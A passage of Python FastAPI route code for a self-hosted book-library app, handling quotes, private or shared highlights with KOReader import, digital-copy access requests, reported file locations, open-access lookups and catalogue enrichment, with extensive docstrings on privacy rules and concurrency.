@refuses(403, 404)
def edit_quote(
    quote_id: RowId,
    payload: QuoteCreate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> Quote | None:
    quote = _quote_for_edit(quote_id, book, current_user, db)
    quote.text = payload.text
    quote.page = payload.page
    quote.note = payload.note
    db.commit()
    return db.query(Quote).options(joinedload(Quote.author)).filter(Quote.id == quote.id).first()


@router.delete("/{book_id}/quotes/{quote_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(403, 404)
def delete_quote(
    quote_id: RowId,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> None:
    db.delete(_quote_for_edit(quote_id, book, current_user, db))
    db.commit()


# ── Highlights ────────────────────────────────────────────────────────────────
#
# A passage a member marked on a reading device, private until its author
# shares it. Two predicates on every read, as notes have: `BookForRead` for the
# Book, `highlight_visible_to` for the row. `models.Highlight` says why this is
# not a quote.

#: The `detail.code` on the 409 when the Book holds no file with the sidecar's
#: fingerprint.
NOT_HELD: Final = "not_held"
#: The `detail.code` on the 409 when a passage is past the length the shelf is
#: shown.
TOO_LONG_TO_SHARE: Final = "too_long_to_share"


@router.get("/{book_id}/highlights", response_model=list[HighlightOut])
def get_highlights(book: BookForRead, db: DbSession, current_user: CurrentUser) -> list[Highlight]:
    """The highlights on this book the caller may read: their own, and the ones
    other members shared. In the device's page order, then as they were made."""
    return (
        db.query(Highlight)
        .options(joinedload(Highlight.author))
        .filter(Highlight.book_id == book.id, highlight_visible_to(current_user.id))
        .order_by(
            nullslast(Highlight.page.asc()),
            nullslast(Highlight.highlighted_at.asc()),
            Highlight.id,
        )
        .all()
    )


@router.post("/{book_id}/highlights/koreader", response_model=HighlightImportOut)
def import_koreader_highlights(
    payload: KoreaderImportIn,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> HighlightImportOut:
    """Write one KOReader sidecar's highlights onto this book, as the caller's.

    Repeatable: a highlight already imported is updated rather than doubled,
    and one the caller deleted here stays deleted. Its sharing is left as the
    member set it while it stays on this book; one the import moves here from
    another book is private again. `koreader_highlights` says how a KOReader
    highlight is identified and what an import never does.

    **409 `not_held` unless this book holds a file carrying the sidecar's
    fingerprint**, so a sidecar lands only on a Book its fingerprint matched
    and never on one a client guessed. Read off the Book's own references,
    which `BookForRead` has already scoped.
    """
    if not file_references.carries(book, payload.partial_md5):
        raise _conflict(NOT_HELD, "This book holds no file with that KOReader fingerprint.")
    counts = koreader_highlights.import_koreader(
        db, book, current_user.id, payload.partial_md5, payload.highlights
    )
    return HighlightImportOut(
        created=counts.created,
        updated=counts.updated,
        unchanged=counts.unchanged,
        left_deleted=counts.left_deleted,
    )


@router.delete("/{book_id}/highlights/{highlight_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def delete_highlight(
    highlight_id: RowId,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> None:
    """Delete one of the caller's own highlights, and keep it deleted: a later
    KOReader import or Readwise pull still carrying the mark leaves it out.

    **404 for any highlight the caller did not write**, shared with them or
    not, and for one on another book. No admin arm, for the reason sharing has
    none: the marks are their author's alone.
    """
    if not highlights.delete_own(db, book, current_user.id, highlight_id):
        raise HTTPException(status_code=404, detail="Highlight not found")


def _highlight_for_sharing(highlight_id: int, book: Book, current_user: User, db: Session) -> Highlight:
    """A highlight on this book that the caller wrote.

    The rule for a row under a Book is in `docs/data-model.md`, under the
    privacy rule. **No admin arm**: sharing speaks for the author, and nobody
    else may publish or withdraw their marks.
    """
    highlight = (
        db.query(Highlight)
        .options(joinedload(Highlight.author))
        .filter(
            Highlight.id == highlight_id,
            Highlight.book_id == book.id,
            highlight_visible_to(current_user.id),
        )
        .first()
    )
    if highlight is None:
        raise HTTPException(status_code=404, detail="Highlight not found")
    if highlight.user_id != current_user.id:
        raise HTTPException(status_code=403, detail="Not allowed to share this highlight")
    return highlight


@router.put("/{book_id}/highlights/{highlight_id}/sharing", response_model=HighlightOut)
@refuses(403, 404)
def set_highlight_sharing(
    highlight_id: RowId,
    payload: HighlightSharingIn,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> Highlight:
    """Share one of the caller's highlights with whoever can see the book, or
    withdraw it.

    **409 `too_long_to_share` for a passage past `QUOTE_TEXT_MAX`**, the
    ceiling a passage shown to the shelf already has. Storage takes longer
    marks so an import refuses none; showing one is the act that ceiling binds.
    Withdrawing is never refused.
    """
    highlight = _highlight_for_sharing(highlight_id, book, current_user, db)
    shared = highlights.share(db, current_user.id, highlight.id, book.id, payload.is_shared)
    if shared is None:
        raise HTTPException(status_code=404, detail="Highlight not found")
    # Judged on the passage the write shared, not the one read above, which
    # an import may have lengthened since.
    if payload.is_shared and len(shared) > QUOTE_TEXT_MAX:
        db.rollback()
        raise _conflict(
            TOO_LONG_TO_SHARE,
            f"A highlight longer than {QUOTE_TEXT_MAX} characters stays private.",
        )
    db.commit()
    db.refresh(highlight)
    return highlight


# ── Access to a digital copy ──────────────────────────────────────────────────
#
# A digital copy (`lending.is_requested_not_lent`) is requested and granted
# rather than lent: `models.AccessRequest` says why, and `routers/loans.py`
# refuses a new loan on one. **The holder is stored on the row** when the request
# is made: the member who added the book then. A request is read by its
# requester and its holder and by nobody else, on a Book the Shelf has already
# let the caller see.

#: The `detail.code` on the 409 a request for a copy that is not digital meets.
NOT_DIGITAL: Final = "not_digital"
#: The 409 when nobody but the caller holds the copy, so there is nobody to ask.
NO_HOLDER: Final = "no_holder"
#: The 409 when the caller already has a request waiting or granted.
ALREADY_REQUESTED: Final = "already_requested"
#: The 409 when the holder answers a request a second time.
ALREADY_ANSWERED: Final = "already_answered"


def _access_requests(book: Book, viewer: User, db: Session) -> RowQuery[AccessRequest]:
    """The requests on this Book the viewer is party to, as requester or holder.

    Keyed on the row's own two members and never on `books.added_by_user_id`,
    so a merge that moves a request onto another member's entry hands it to
    nobody new.
    """
    return (
        db.query(AccessRequest)
        .options(
            joinedload(AccessRequest.requested_by),
            joinedload(AccessRequest.holder),
            joinedload(AccessRequest.decided_by),
        )
        .filter(
            AccessRequest.book_id == book.id,
            or_(
                AccessRequest.requested_by_user_id == viewer.id,
                AccessRequest.holder_user_id == viewer.id,
            ),
        )
    )


def _conflict(code: str, message: str) -> HTTPException:
    return HTTPException(
        status_code=status.HTTP_409_CONFLICT,
        detail={"message": message, "code": code},
    )


@router.get("/{book_id}/access-requests", response_model=list[AccessRequestOut])
def list_access_requests(book: BookForRead, db: DbSession, current_user: CurrentUser) -> list[AccessRequest]:
    """The requests for access to this copy that the caller is party to.

    Those the caller holds and those the caller made, oldest first.
    """
    return (
        _access_requests(book, current_user, db).order_by(AccessRequest.requested_at, AccessRequest.id).all()
    )


@router.post(
    "/{book_id}/access-requests",
    response_model=AccessRequestOut,
    status_code=status.HTTP_201_CREATED,
)
def request_access(book: BookForRead, db: DbSession, current_user: CurrentUser) -> AccessRequest | None:
    """Ask the holder of a digital copy for access to it.

    The holder is the member who added the book, recorded now and never
    changed. Refused with `no_holder` and stored nowhere when that is the
    caller or nobody: a request nobody can answer is not a request.

    A grant records that access was given and shares no file: Endpaper holds
    none, so the copy itself changes hands outside the app.
    """
    if not lending.is_requested_not_lent(book):
        raise _conflict(NOT_DIGITAL, "Only a digital copy is requested.")
    holder = book.added_by_user_id
    if holder is None or holder == current_user.id:
        raise _conflict(NO_HOLDER, "Nobody else holds this copy to ask.")
    # A declined request may be asked again; a waiting or granted one may not.
    open_or_granted = (
        _access_requests(book, current_user, db)
        .filter(
            AccessRequest.requested_by_user_id == current_user.id,
            or_(AccessRequest.granted.is_(None), AccessRequest.granted.is_(True)),
        )
        .first()
    )
    if open_or_granted is not None:
        raise _conflict(ALREADY_REQUESTED, "You have already asked for this copy.")
    created = AccessRequest(book_id=book.id, requested_by_user_id=current_user.id, holder_user_id=holder)
    db.add(created)
    db.commit()
    return _access_requests(book, current_user, db).filter(AccessRequest.id == created.id).first()


@router.put("/{book_id}/access-requests/{request_id}", response_model=AccessRequestOut)
@refuses(403, 404)
def decide_access(
    request_id: RowId,
    payload: AccessDecision,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> AccessRequest | None:
    """The holder grants or declines a waiting request. Nothing expires and
    nothing is returned, so a decision is final.

    404 for a request the caller is not party to; 403 for its requester.
    """
    found = _access_requests(book, current_user, db).filter(AccessRequest.id == request_id).first()
    if found is None:
        raise HTTPException(status_code=404, detail="Request not found")
    if found.holder_user_id != current_user.id:
        raise HTTPException(status_code=403, detail="Only the holder answers a request")
    if found.granted is not None:
        raise _conflict(ALREADY_ANSWERED, "This request has already been answered.")
    found.granted = payload.granted
    found.decided_by_user_id = current_user.id
    found.decided_at = datetime.now(UTC).replace(tzinfo=None)
    db.commit()
    return _access_requests(book, current_user, db).filter(AccessRequest.id == found.id).first()


# ── Digital references ────────────────────────────────────────────────────────
#
# Where a Member says one of their book files is. **No bytes reach this server
# on any route below**: the client parses the file and sends metadata, so
# nothing here has been read, opened or checked, and every value stored is a
# claim by whoever holds a session. `models.DigitalReference` carries the rest,
# including why `confirmed_at` is not "last seen".
#
# **Every route in this section is per book and goes through `dependencies`**,
# so the privacy rule reaches a reference exactly as it reaches any other field
# on a book: a reference on a book the caller cannot see is a 404 on the book,
# never a row. Every read and write of one Book's references is in
# `file_references`, which `tests/test_shelf.py`'s fourth pass reports because
# `digital_references` is book owned; each read carries its reason in
# `BOOK_OWNED_READERS`. This section keeps the 404 and the 409s.
#
# **The fifth route is not here and not per book**: `GET /digital-references/
# missing` reads the flag across the shelf and is declared before `/{book_id}`,
# which is why it sits with `/quotes` rather than with its own family. It is
# scoped by the Shelf and by nothing else, which is this table's rule and not a
# looser reading of it: a reference has no Member of its own.


@router.get("/{book_id}/digital-references", response_model=list[DigitalReferenceOut])
def list_digital_references(book: BookForRead, db: DbSession) -> list[DigitalReference]:
    """Where this book's files have been reported to be.

    **Served here rather than on `BookOut`**, like notes and quotes and unlike
    tags. A listing of 25 books would otherwise selectin-load this relationship
    onto every row to render something no listing shows, which is the N+1
    `_books_to_out` exists to avoid.

    Nothing in the response has been verified by this server. `confirmed_at` is
    when it was last **told** the file was there.
    """
    return file_references.references_on(db, book)


#: The `detail.code` on the 409 when a new location would put the Book past
#: `MAX_DIGITAL_REFERENCES_PER_BOOK`. Spelt as `routers/loans.py` spells its
#: codes. The client's landing module, `frontend/src/lib/fileLanding.ts`, which
#: the Scan page and the Settings card both land a picked file through, compares
#: against both literals, and `tests/routers/test_books_digital_references.py`
#: holds the two spellings equal across the trees.
REFERENCE_CEILING: Final = "reference_ceiling"
#: The `detail.code` on the 409 when another Book the caller can see already
#: holds the location. `detail.book_id` names it.
FILE_HELD_ELSEWHERE: Final = "file_held_elsewhere"


@router.post("/{book_id}/digital-references", response_model=DigitalReferenceOut)
@station_route
def report_digital_reference(
    payload: DigitalReferenceIn,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> DigitalReference:
    """A client reporting that it found this book's file at this location.

    **Idempotent on the location, and that is the design rather than a
    convenience.** A reference is identified by where the file is, so the same
    report twice is one reference: re-importing a folder somebody imported last
    month refreshes those rows instead of doubling them, which at the scale this
    runs at (a directory pick is hundreds of files in one gesture) is the
    difference between a feature and a mess.

    **200 rather than 201** for the same reason: the route is not a create. What
    happened to a given location is answerable by reading the list back, and a
    status that varied would be one more thing for a client committing 300
    files to branch on.

    **A report fills in what the row is missing and never replaces a different
    fingerprint**, the rule a folder sweep and a merge keep too. Size,
    modification time and digest are written together, and only where every
    half already stored is the same as the one sent: a root is only a folder
    name, so two members' folders can share it and a path beneath it, and a
    replacing report would put one member's file's fingerprint on the other's.
    **`root_confirmed` only rises**: a bare filename report does not undo a
    directory pick's corroboration.

    **A sighting clears `missing_since`.** Something has now looked and found
    it, which is the only evidence that ever contradicts a miss.

    **A new location another Book the caller can see already holds is refused
    with 409 `file_held_elsewhere`**, naming that Book in `book_id`, so a
    location belongs to one Book among those a member can see. A Book the
    caller cannot see answers as no Book, since a refusal would confirm
    somebody privately holds that exact file. A location two Books held before
    this rule is left as it is, and either may still re-confirm it.

    The per book ceiling is counted here rather than trusted to the payload,
    which bounds one request and not the total: past
    `MAX_DIGITAL_REFERENCES_PER_BOOK` a new location is refused with 409
    `reference_ceiling`. The count follows the insert, under a lock a merge onto
    the Book takes too. It binds a **new** location only, so a book already at
    the ceiling can still re-confirm what it holds.
    """
    try:
        reported = file_references.report(db, current_user.id, book.id, payload)
    except file_references.HeldElsewhere as held:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": "Another book already holds the file at this location",
                "code": FILE_HELD_ELSEWHERE,
                "book_id": held.book_id,
            },
        ) from None
    except file_references.CeilingReached:
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": (f"This book already holds {MAX_DIGITAL_REFERENCES_PER_BOOK} file references"),
                "code": REFERENCE_CEILING,
            },
        ) from None
    db.commit()
    db.refresh(reported)
    return reported


@router.post(
    "/{book_id}/digital-references/{reference_id}/missing",
    response_model=DigitalReferenceOut,
)
@refuses(404)
def report_digital_reference_missing(
    reference_id: RowId,
    book: BookForWrite,
    db: DbSession,
) -> DigitalReference:
    """A client reporting that it looked and the file was not there.

    **The row is flagged and never deleted**, and that refusal is the whole
    route. A phone that cannot reach the NAS reports every file on the NAS
    missing and is telling the truth about what it can see; acting on it would
    let one browser with a drive unplugged erase the household's record of where
    its library is. The flag is for a person to read.

    **The timestamp does not move on a second report**, because the column
    records when this was *first* said. A client re-checking hourly would
    otherwise keep resetting the age of the problem to nothing.

    Reversed by an ordinary sighting: something looked and found it.
    """
    reference = file_references.reference_on(db, book, reference_id)
    if reference is None:
        raise HTTPException(status_code=404, detail="Digital reference not found")
    if file_references.miss(reference):
        db.commit()
        db.refresh(reference)
    return reference


@router.delete(
    "/{book_id}/digital-references/{reference_id}",
    status_code=status.HTTP_204_NO_CONTENT,
)
@refuses(404)
def forget_digital_reference(
    reference_id: RowId,
    book: BookForWrite,
    db: DbSession,
) -> None:
    """Forget a reference, because a Member said to.

    The one way a row leaves this table short of the book being purged. It is
    deliberately not what a missing report does: a person deciding the file is
    gone and a browser that could not see it are different statements, and only
    the first is evidence.
    """
    reference = file_references.reference_on(db, book, reference_id)
    if reference is None:
        raise HTTPException(status_code=404, detail="Digital reference not found")
    file_references.forget(db, reference)
    db.commit()


# ── Store identifiers ─────────────────────────────────────────────────────────


def _book_identifier_for(book: Book, identifier_id: int, db: Session) -> BookIdentifier:
    """One identifier belonging to **this** book, or 404.

    The rule for a row under a Book is in `docs/data-model.md`, under the
    privacy rule.
    """
    identifier = (
        db.query(BookIdentifier)
        .filter(
            BookIdentifier.id == identifier_id,
            BookIdentifier.instance_id == book.instance_id,
        )
        .first()
    )
    if identifier is None:
        raise HTTPException(status_code=404, detail="Identifier not found")
    return identifier


@router.delete(
    "/{book_id}/identifiers/{identifier_id}",
    status_code=status.HTTP_204_NO_CONTENT,
)
@refuses(404)
def forget_book_identifier(
    identifier_id: RowId,
    book: BookForWrite,
    db: DbSession,
) -> None:
    """Remove a wrong identifier. Importing again does not put it back.

    **The only correction there is**, and it is deliberately destructive rather
    than an edit. `models.BookIdentifier` carries the reasoning and
    `forget_author_identifier` is where this app first made the trade: a store
    or a reader can be wrong, a fact that cannot be corrected is a trap rather
    than an invariant, and what stays refused is retyping a row to a different
    value, because that is the operation that turns a guess into something
    reading as a catalogue's assertion.

    **Unlike the author route, nothing re-asserts this one**, and the summary
    line says exactly that much because a client generates its own prose from
    it. An author's identifier is written again by the next catalogue record
    the server fetches. `add_identifiers` is reached from `_create_book`, which
    both adding routes share and which always builds a new Book, so what
    re-importing the store file could offer is a Book rather than the row; and
    from the open access accept, which writes a DOI back only when a member asks.

    **Whether it offers one at all is conditional, and `models.BookIdentifier`
    is where the condition lives.** Not restated here: a second copy of the
    condition is a second thing to keep true.

    **Whoever may write the book**, which is the rule for its tags, its cover
    and its digital references and is not a softer one here: the row carries no
    Member of its own, so its permission is the book's entirely. A book the
    caller cannot see is **404**, identical to one that is not there, and so is
    an identifier belonging to a different book. The row is the instance's, so
    a private item whose instance reaches beyond its adder is refused with a
    409 (`_refuse_a_description_beyond_its_adder`).
    """
    db.delete(_book_identifier_for(book, identifier_id, db))
    _refuse_a_description_beyond_its_adder(db, book, [BookIdentifier.__tablename__])
    db.commit()


# ── Online links ──────────────────────────────────────────────────────────────


@router.delete(
    "/{book_id}/online-links/{link_id}",
    status_code=status.HTTP_204_NO_CONTENT,
)
@refuses(404)
def forget_online_link(
    link_id: RowId,
    book: BookForWrite,
    db: DbSession,
) -> None:
    """Remove a wrong or unwanted catalogue link from a book.

    The only correction there is, `forget_book_identifier`'s trade: any member
    who may import a MARC file can add links to a book they may see, so one who
    may write the book can take one off. Importing the record again puts it
    back. Whoever may write the book; a book the caller cannot see is 404, and
    so is a link belonging to a different book. Refused with a 409 as
    `forget_book_identifier` is, since the link is the instance's.

    **Looked up in the book's own links**, one load of at most eight rows,
    rather than by a query on the link id, so the pairing with this book is the
    collection itself.
    """
    link = next((row for row in book.online_links if row.id == link_id), None)
    if link is None:
        raise HTTPException(status_code=404, detail="Link not found")
    book.online_links.remove(link)
    _refuse_a_description_beyond_its_adder(db, book, [OnlineLink.__tablename__])
    db.commit()


# ── Open access ───────────────────────────────────────────────────────────────


@router.get("/{book_id}/open-access", response_model=OpenAccessOfferOut)
async def offer_open_access(
    book: BookForWrite, db: DbSession, current_user: CurrentUser
) -> OpenAccessOfferOut:
    """A free legal online copy of this book, and its DOI, found for a member to accept.

    **Nothing is stored**: an offer is this response, never a row (owner,
    Q208), and `POST` here is what keeps it. The DOI is the one the Book
    carries, or the one Crossref registers for its ISBN; the copy is the best
    one Unpaywall knows of that DOI, asked only while an admin has set the
    contact address Unpaywall requires (`copy_asked`).

    **Whoever may write the book**, the rule its links and identifiers keep,
    so a private book is asked about only by its own member. Only the ISBN,
    then the DOI, leave this server (`open_access`), and only on this request:
    a book with neither asks nobody and spends nothing of the member's
    lookup budget. **503** where either service fails to answer.
    """
    found = await _look_up_open_access(book, db, current_user)
    return OpenAccessOfferOut(
        doi=found.doi,
        doi_stored=found.doi is not None and _carries_doi(book, found.doi),
        open_copy=None
        if found.copy is None
        else OpenCopyOut.model_validate(found.copy, from_attributes=True),
        link_stored=found.copy is not None and _carries_link(book, found.copy.url),
        copy_asked=found.copy_asked,
    )


@router.post("/{book_id}/open-access", response_model=BookOut)
async def accept_open_access(
    payload: OpenAccessAcceptIn,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Keep the offer's DOI as an identifier, its copy as a link, or both.

    **Asked again rather than taken from the request**, so what is stored is
    what Crossref and Unpaywall answered and never a value a client sent: the
    payload names the halves, `OpenAccessAcceptIn`. A half the services no
    longer answer, or one the book already carries, adds nothing.

    The DOI goes through `identifiers.add_identifiers` and its per Book cap;
    the link is a `version` relation with no label, under the per Book cap of
    eight, as a MARC import's are. Both are the instance's, so a private item
    whose instance reaches beyond its adder is refused with a 409 and nothing
    written (`_refuse_a_description_beyond_its_adder`), and **404** where a
    merge deleted the Book while this waited for its hold.
    """
    found = await _look_up_open_access(book, db, current_user)
    doi = found.doi if payload.doi else None
    url = found.copy.url if payload.link and found.copy is not None else None
    _keep_or_404(book, doi, url, db)
    return book_to_out(book, current_user, db)


def _keep_or_404(book: Book, doi: str | None, url: str | None, db: Session) -> None:
    """`keep_open_access`, a Book a merge deleted while it waited answered as 404."""
    if keep_open_access(book, doi, url, db) is None:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Book not found")


def keep_open_access(book: Book, doi: str | None, url: str | None, db: Session) -> bool | None:
    """Write the DOI and the link the Book lacks, and commit. Answers whether anything was written.

    **The one writer of an accepted offer**, for a member's accept above and
    an admin's accept from a run (`routers/open_access.py`): each hands it the
    values the services answered, never a client's. Raises the 409 of
    `_refuse_a_description_beyond_its_adder`, with nothing written. **None
    where a merge deleted the Book while this waited**, so each caller answers
    it in its own terms: the member's accept as 404, the run's as not kept.

    **Every answer ends the transaction**, a commit or a rollback: where a
    half landed between the load and the hold, nothing is written but the
    Book is still held, and the run's accept going on to the next Book would
    hold two in the client's order, which `database.hold_book_ceilings` says
    deadlocks against a merge holding them the other way.
    """
    changed = _keep_open_access(book, doi, url, db)
    if not changed:
        db.rollback()
        return None if changed is None else False
    _refuse_a_description_beyond_its_adder(db, book, changed)
    db.commit()
    db.refresh(book)
    return True


async def _look_up_open_access(book: Book, db: Session, member: User) -> open_access.Offer:
    """The Book's DOI and its best free copy, a service's failure answered as 503.

    **The limiter after the local answer**, as `Enquiry.for_a_member_request`
    puts its own refusals first: a book with no DOI and no ISBN asks nobody,
    so it spends nothing.
    """
    email = settings_store.open_access_email(db)
    stored = _stored_doi(book)
    if stored is None and not book.isbn:
        return open_access.Offer(doi=None, copy=None, copy_asked=False)
    metadata_limiter.check(member.username)
    return await _ask_open_access(book, stored, email)


def _stored_doi(book: Book) -> str | None:
    """The DOI the Book already carries, which `_look_up_open_access` sends rather than asking Crossref."""
    return next((row.value for row in book.identifiers if row.scheme == BookIdentifierScheme.DOI), None)


async def _ask_open_access(book: Book, stored: str | None, email: str) -> open_access.Offer:
    """`open_access.offer` for this Book, a service's failure answered as 503."""
    try:
        return await open_access.offer(book.isbn or "", stored, email)
    except OpenAccessError as failure:
        raise HTTPException(status_code=status.HTTP_503_SERVICE_UNAVAILABLE, detail=str(failure)) from None


def _carries_doi(book: Book, doi: str) -> bool:
    """Whether the Book already holds `doi` as an identifier."""
    return any(row.scheme == BookIdentifierScheme.DOI and row.value == doi for row in book.identifiers)


def _carries_a_doi(book: Book) -> bool:
    """Whether the Book holds any DOI at all, as `_open_access_to_add` asks."""
    return any(row.scheme == BookIdentifierScheme.DOI for row in book.identifiers)


def _carries_link(book: Book, url: str) -> bool:
    """Whether the Book already holds `url` as an online link."""
    return any(row.url == url for row in book.online_links)


def _open_access_to_add(book: Book, doi: str | None, url: str | None) -> tuple[str | None, str | None]:
    """The DOI and the link `_keep_open_access` would add to the Book as loaded.

    **The one place that says whether a row is added**, `importing._links_to_add`'s
    rule: the check before the hold and the write after it both read this. A
    link past the per Book cap is not added; the DOI's cap is `add_identifiers`'.
    **No DOI beside one the Book already carries**, whatever its value: a merge
    landing a different DOI while this waited for the hold would otherwise
    leave the Book with two.
    """
    new_doi = doi if doi is not None and not _carries_a_doi(book) else None
    room = len(book.online_links) < MAX_ONLINE_LINKS_PER_BOOK
    new_url = url if url is not None and room and not _carries_link(book, url) else None
    return new_doi, new_url


def _keep_open_access(book: Book, doi: str | None, url: str | None, db: Session) -> list[str] | None:
    """Add the DOI and the link the Book lacks. Answers the tables it wrote.

    **Counted under `database.hold_book_ceilings`**, for `importing._keep_links`'
    reason: a merge may be carrying rows onto this Book, and counted beside it
    the Book lands past a cap. So the rows are read again after the hold, and
    the hold is taken only where the loaded rows show one this would add,
    since it holds the Book against every edit until the commit. **None where a
    merge deleted the Book while this waited**, before anything is written.
    """
    if _open_access_to_add(book, doi, url) == (None, None):
        return []
    if not hold_book_ceilings(db, book.id):
        return None
    db.refresh(book, ["instance_id", "instance"])
    db.refresh(book.instance, ["online_links", "identifiers"])
    new_doi, new_url = _open_access_to_add(book, doi, url)
    changed: list[str] = []
    if new_doi is not None and add_identifiers(
        book, [BookIdentifierIn(scheme=BookIdentifierScheme.DOI, value=new_doi)], db
    ):
        changed.append(BookIdentifier.__tablename__)
    if new_url is not None:
        book.online_links.append(OnlineLink(url=new_url, label=None, relation=LinkRelationship.VERSION))
        changed.append(OnlineLink.__tablename__)
    return changed


# ── Library link ──────────────────────────────────────────────────────────────


@router.get("/{book_id}/library-link", response_model=LibraryLinkOut)
def read_library_link(book: BookForRead, db: DbSession) -> LibraryLinkOut:
    """This book's "find it at my library" link, an OpenURL to the library's link resolver.

    **Null while no admin has set a resolver**, and the page then shows no
    link. **Whoever may read the book**, since the link carries only its
    title, ISBN and DOI, which the book page shows that reader already; a book
    the caller cannot see is 404. Nothing leaves this server: the link is
    followed, or not, by the member's browser.
    """
    base = settings_store.link_resolver_url(db)
    if not base:
        return LibraryLinkOut()
    doi = _stored_doi(book)
    return LibraryLinkOut(url=openurl.library_link(base, title=book.title, isbn=book.isbn, doi=doi))


# ── Enrichment ────────────────────────────────────────────────────────────────


@router.post("/{book_id}/enrich", response_model=BookEnrichmentOut)
async def enrich_book(
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
    overwrite: Annotated[bool, Query(description="Replace fields that already have a value")] = False,
) -> BookEnrichmentOut:
    """Fill in the fields a book is missing, from every catalogue available.

    Matched by ISBN when there is one, which runs the full merged chain; then by
    the book's own Google Books volume id, where it carries one and the library
    asks Google Books; and by title and author otherwise, which runs the ranked
    search. **Exact keys first, and the store identifier is an exact key**: a
    book imported from Google Play Books carries a volume id and no ISBN, so
    without that middle step it is matched by its title, which is the weakest
    instrument here. **Which
    catalogues either of those asks is the library's own provider list**, set
    in Settings: the roster holds lookup sources that answer an ISBN and search
    sources that answer a title, the leading pair is asked together
    and the rest one at a time, and a source switched off is not asked on either
    path. Google Books answers only when its own section is on and a key is in
    force, so a library missing either asks one fewer on each path.

    **No API key is required.** This was Google-only and refused outright
    without a key, which made it useless for exactly the books the German and
    French catalogues were added for: a 978-3 ISBN that Google does not carry
    would report "no key" rather than the full record the DNB was holding.

    Only empty scalar fields are filled unless `overwrite` is set: enrichment
    adds what is missing, it does not overrule what somebody typed.

    **It writes what a refresh writes, less the title.**
    Categories, the series, the Google Books volume id and Classifications
    need a selected candidate through `enrich/apply`: this record was chosen by
    no Member. The volume id says which volume this book is, and a wrong one
    silently drops the book out of the identifier backfill. The one exception
    is a record found by the book's own volume id and carrying that id, which
    records it, as the identifier backfill does.
    """
    # One `Enquiry` for all three paths below, because they must not be able to
    # ask different sets of catalogues or send a different login. It holds the
    # access privately, so there is nothing here to rebuild between them.
    enquiry = catalogue_access.Enquiry.for_a_member_request(db, member=current_user.username)
    # **Refused up front rather than per half.** Both halves are optional on
    # their own, so without this a library with nothing switched on got the
    # lookup's 409 and then the search's failure from one request. Asking
    # nothing is one answer, not two.
    enquiry.refuse_if_nothing_is_asked()

    # A `Record` on every path, applied through `evidence.apply_record` or
    # `evidence.apply_own_volume`, neither of which writes a Classification
    # under any policy. That is ADR 0006 held by the doors rather than by this
    # handler remembering.
    found, own_volume, assertions = await _found_by_exact_key(
        book, _counting(db, enquiry.lookup), enquiry.volume
    )
    recorded = RecordedAssertions(stored=[], refused=[])

    if found is None:
        # No ISBN, no resolvable store identifier, or nobody carries this
        # edition under either.
        found = await _found_by_title(book, enquiry.search)

    if found is None:
        return BookEnrichmentOut(
            book=_with_refusals(book_to_out(book, current_user, db), recorded),
            updated_fields=[],
            found=False,
        )

    # Bounded inside `evidence` rather than trusted: `found` is whatever a
    # catalogue answered. No Member chose it, so it writes neither a
    # Classification nor `evidence.SELECTED_ONLY`, except `google_books_id`
    # where the Book's own volume id found it and the record carries that id,
    # as the backfill writes it.
    policy = evidence.Policy.OVERWRITE if overwrite else evidence.Policy.FILL_GAPS
    if own_volume is not None:
        updated = evidence.apply_own_volume(book, found, own_volume, policy)
    else:
        updated = evidence.apply_record(book, found, policy)
    _refuse_a_description_beyond_its_adder(db, book, updated)
    if updated:
        # `to_thread` because this handler is a coroutine. See refresh_metadata.
        await asyncio.to_thread(_store_cover, book)
        db.commit()
        db.refresh(book)

    # **Below `evidence.apply_record`, and below the commit, and both matter.**
    #
    # Below `evidence.apply_record` because it skips `author` whenever the Book already has
    # one and `overwrite` is false, which is the default. Recorded above it, the
    # credit line was whatever it had been, the catalogue's spelling of the
    # author had never been adopted, and identifiers were filed under spellings
    # no Book carried: invisible, undeletable, reported as stored.
    #
    # Below the commit for the reason `refresh_metadata` states: this helper
    # commits internally, so between the write and `db.commit()` it decided
    # the transaction boundary for the Book's own pending fields, with
    # `_store_cover` sitting in the gap. That is safe today only because
    # `covers.resolve_and_store` does not raise, which is a property of another
    # module rather than of this one. Here nothing of the Book's is pending.
    recorded = Authorship.seen_by(db, current_user.id).record_catalogue_assertions(
        assertions, credited=book.author
    )

    return BookEnrichmentOut(
        book=_with_refusals(book_to_out(book, current_user, db), recorded),
        updated_fields=updated,
        found=True,
    )


class _TitleSearch(Protocol):
    """`Enquiry.search`'s exact signature. A `Callable` cannot spell a keyword
    only `limit`, and `Callable[..., ...]` stops mypy reading the call."""

    async def __call__(self, query: str, *, limit: int) -> list[catalogue.Record]: ...


async def _found_by_title(book: Book, search: _TitleSearch) -> catalogue.Record | None:
    """The record `enrich_book` falls back on: the best of a ranked search for
    the book's title and author, or None where nothing answers."""
    query = " ".join(part for part in (book.title, book.author) if part)
    matches = await search(query, limit=1)
    return matches[0] if matches else None


async def _found_by_exact_key(
    book: Book, lookup: _AskByKey, volume_of: _AskByKey
) -> tuple[catalogue.Record | None, str | None, tuple[catalogue.AuthorityAssertion, ...]]:
    """The record `enrich_book` finds by an exact key, the ISBN before the volume id.

    Answers the record, the volume id that found it where one did, and the
    authority assertions it carries where the ISBN found it. `None` for the
    record where neither key found one, and the route falls back on its title.
    """
    if book.isbn:
        result = await lookup(book.isbn)
        # `found`, like `lookup_isbn` and `refresh_metadata`, rather than a bare
        # test for the record. This is the third consumer of a `Lookup` and the
        # only one that writes to a Book without telling the Member why nothing
        # happened, so it is the one that must not decide on a different
        # question from its two siblings.
        if result.found:
            assert result.record is not None  # noqa: S101  narrowing, not validation
            # **Only on this branch.** A record found by the Book's own ISBN
            # asserts who wrote *this* Book; the title and author search
            # asserts who wrote something with a similar name, which is a
            # candidate and reaches the store only through
